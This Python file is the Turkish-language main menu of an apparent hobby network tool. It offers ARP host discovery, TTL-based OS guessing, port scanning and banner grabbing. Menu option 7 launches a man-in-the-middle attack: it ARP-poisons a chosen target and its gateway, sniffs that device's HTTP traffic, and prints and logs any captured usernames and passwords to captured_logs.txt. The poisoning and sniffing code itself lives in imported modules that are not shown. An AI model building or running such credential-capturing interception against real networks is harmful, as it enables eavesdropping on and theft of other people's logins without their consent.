import sys
from network_scanner import Scan
from detect_os import os_detect_with_ttl
from port_scanner import port_scan_menu
from banner_grabber import banner_grab_menu
from sniffer import HTTPSniffer
from arp_poison import ARPPoison
from scapy.all import conf as scapy_conf
import os

def scan(dest_ip):
    """ Ağdaki cihazları tarar ve OS tespiti yapar"""

    print("\n" + "=" * 80)
    print("         AĞ TARAMA VE OS TESPİT ARACI")
    print("=" * 80)

    # 1. ARP ile cihazları bul
    scanner = Scan()
    devices = scanner.Arp(dest_ip)

    if not devices:
        print("\n[!] Hiç cihaz bulunamadı!")
        return
    
    print("\n" + "=" * 80)
    print("         İŞLETİM SİSTEMİ TESPİTİ YAPILIYOR...")
    print("=" * 80)

    print("\nIp Adresi\t\tMac Adresi\t\t\tVendor\t\t\tOS Tahmini")
    print("-" * 120)

    for device in devices:
        ip = device['ip']
        mac = device['mac']
        vendor = device['vendor']

        # OS tespiti yap
        os_predict = os_detect_with_ttl(ip)

        # Tabloya yazdır
        print(f"{ip}\t\t{mac}\t{vendor[:30]}\t\t{os_predict}")
        print("-" * 120)

    print(f"\n[+] Toplam {len(devices)} cihaz tespit edildi.")

def only_os_detect():
    print("\n" + "=" * 40)
    print("     OS TESPİT ARACI")
    print("=" * 40)

    ip = input("\nIP adresini girin: ")

    if not ip.strip():
        print("[!] Geçersiz IP!")
        return
    
    os_predict = os_detect_with_ttl(ip)
    print(f"\n[+] {ip} -> {os_predict}")

def only_network_scan():
    scanner = Scan()

    print("\n" + "=" * 40)
    print("         AĞ TARAMA ARACI")
    print("=" * 40)
    print("1. Varsayılan ağı tara (192.168.1.0/24)")
    print("2. Özel IP aralığı gir")
    print("3. Geri")

    choice = input("\nSeçiminiz: ")

    match choice:
        case "1":
            scanner.Arp('192.168.1.0/24')
        case "2":
            print("\n[+] Özel ağ aralığı girin")
            print("    Örnek: 192.168.1.0/24 veya 10.0.0.0/24")
            ip_range = input("    IP aralığı: ")
            if ip_range.strip():
                scanner.Arp(ip_range)
            else:
                print("[!] Geçersiz Giriş!")
        case "3":
            return
        case _:
            print("[!] Hatalı Seçim")

def combined_scan_menu():
    print(f"\n[+] Tam keşif aracı başlatılıyor...")
    os.system("python3 combined_scan.py")


# ============= MITM SALDIRISI MENÜSÜ =============
def mitm_attack_menu():
    """MITM saldırısını başlat (manuel MAC girişli)"""
    print("\n" + "=" * 50)
    print("       MITM SALDIRISI MODÜLÜ")
    print("=" * 50)
    print("[!] Bu modül ARP poisoning ile hedefin trafiğini dinler")
    print("[!] Hedef cihazın HTTP trafiğindeki şifreleri yakalar")
    print("[!] Eğer MAC adresi otomatik bulunamazsa, manuel giriş istenir")
    print("-" * 50)
    
    target = input("\n[?] Hedef IP adresi: ")
    if not target.strip():
        print("[!] Geçersiz IP!")
        return
    
    gateway = input("[?] Gateway IP adresi (örn: 192.168.1.1): ")
    if not gateway.strip():
        print("[!] Geçersiz gateway!")
        return
    
    print("\n[+] MITM saldırısı başlatılıyor...")
    print("[!] Bu işlem root yetkisi gerektirir!")
    
    # Hedefe giden interface'i önceden tespit et
    iface, _, _ = scapy_conf.route.route(target)
    print(f"[+] Kullanılacak interface: {iface}")

    # ARP poisoning ve Sniffer nesnelerini oluştur
    poisoner = ARPPoison()
    sniffer = HTTPSniffer()

    # Sniffer'ı doğru interface'de başlat
    sniffer.start(iface=iface)

    # ARP poisoning'i başlat (MAC'ler otomatik veya manuel istenecek)
    poisoner.start(target, gateway)
    
    print("\n" + "=" * 50)
    print("       MITM AKTİF - DİNLEMEDE")
    print("=" * 50)
    print("[!] Hedef cihazda HTTP kullanan bir siteye giriş yapın")
    print("[!] Yakalanan şifreler ekranda görünecek")
    print("[!] Log dosyası: captured_logs.txt")
    print("\n[!] Durdurmak için Enter'a basın...")
    
    input()
    
    # Saldırıyı durdur
    print("\n[+] MITM saldırısı durduruluyor...")
    poisoner.stop()
    sniffer.stop()
    
    # Yakalanan verileri göster
    captured = sniffer.get_captured_data()
    if captured:
        print(f"\n[+] Toplam {len(captured)} credential yakalandı!")
        for c in captured:
            print(f"    - {c}")
    else:
        print("\n[!] Hiç credential yakalanamadı.")


def ana_menu():
    """Ana menü"""
    while True:
        print("\n" + "=" * 50)
        print("       AĞ GÜVENLİK ARACI - ANA MENÜ")
        print("=" * 50)
        print("1. Ağ Tara + OS Tespit (Birlikte)")
        print("2. Sadece Ağ Tara")
        print("3. Sadece OS Tespit (Tek IP)")
        print("4. Port Tarama (Hızlı)")
        print("5. Banner Grabber")
        print("6. AÇık Port + Banner Grabber")
        print("7. MITM Saldırısı (ARP Poisoning + Sniffer)") 
        print("8. Çıkış")
        print("-" * 50)
        
        try:
            choice = int(input("Seçiminiz: "))
        except ValueError:
            print("\n[!] Lütfen geçerli bir sayı girin!")
            continue
        
        match choice:
            case 1:
                print("\n[+] Ağ tarama ve OS tespiti yapılıyor...")
                print("[?] Hangi ağı taramak istiyorsunuz?")
                print("    1. Varsayılan (192.168.1.0/24)")
                print("    2. Özel aralık")
                
                selection = input("Seçiminiz: ")
                
                if selection == "1":
                    scan('192.168.1.0/24')
                elif selection == "2":
                    ip_range = input("IP aralığı: ")
                    if ip_range.strip():
                        scan(ip_range)
                    else:
                        print("[!] Geçersiz giriş!")
                else:
                    print("[!] Hatalı seçim!")
            
            case 2:
                only_network_scan()
            
            case 3:
                only_os_detect()
            
            case 4:
                port_scan_menu()
            
            case 5:
                banner_grab_menu()

            case 6:
                combined_scan_menu()

            case 7:                           
                mitm_attack_menu()

            case 8:
                print("\n[+] Programdan çıkılıyor...")
                break
            
            case _:
                print("\n[!] Hatalı seçim! Lütfen 1-4 arasında bir sayı girin.")
        
        input("\nDevam etmek için Enter'a basın...")


# Programı çalıştır
if __name__ == "__main__":
    try:
        ana_menu()
    except KeyboardInterrupt:
        print("\n\n[+] Program kullanıcı tarafından durduruldu.")
    except Exception as e:
        print(f"\n[!] Beklenmeyen hata: {e}")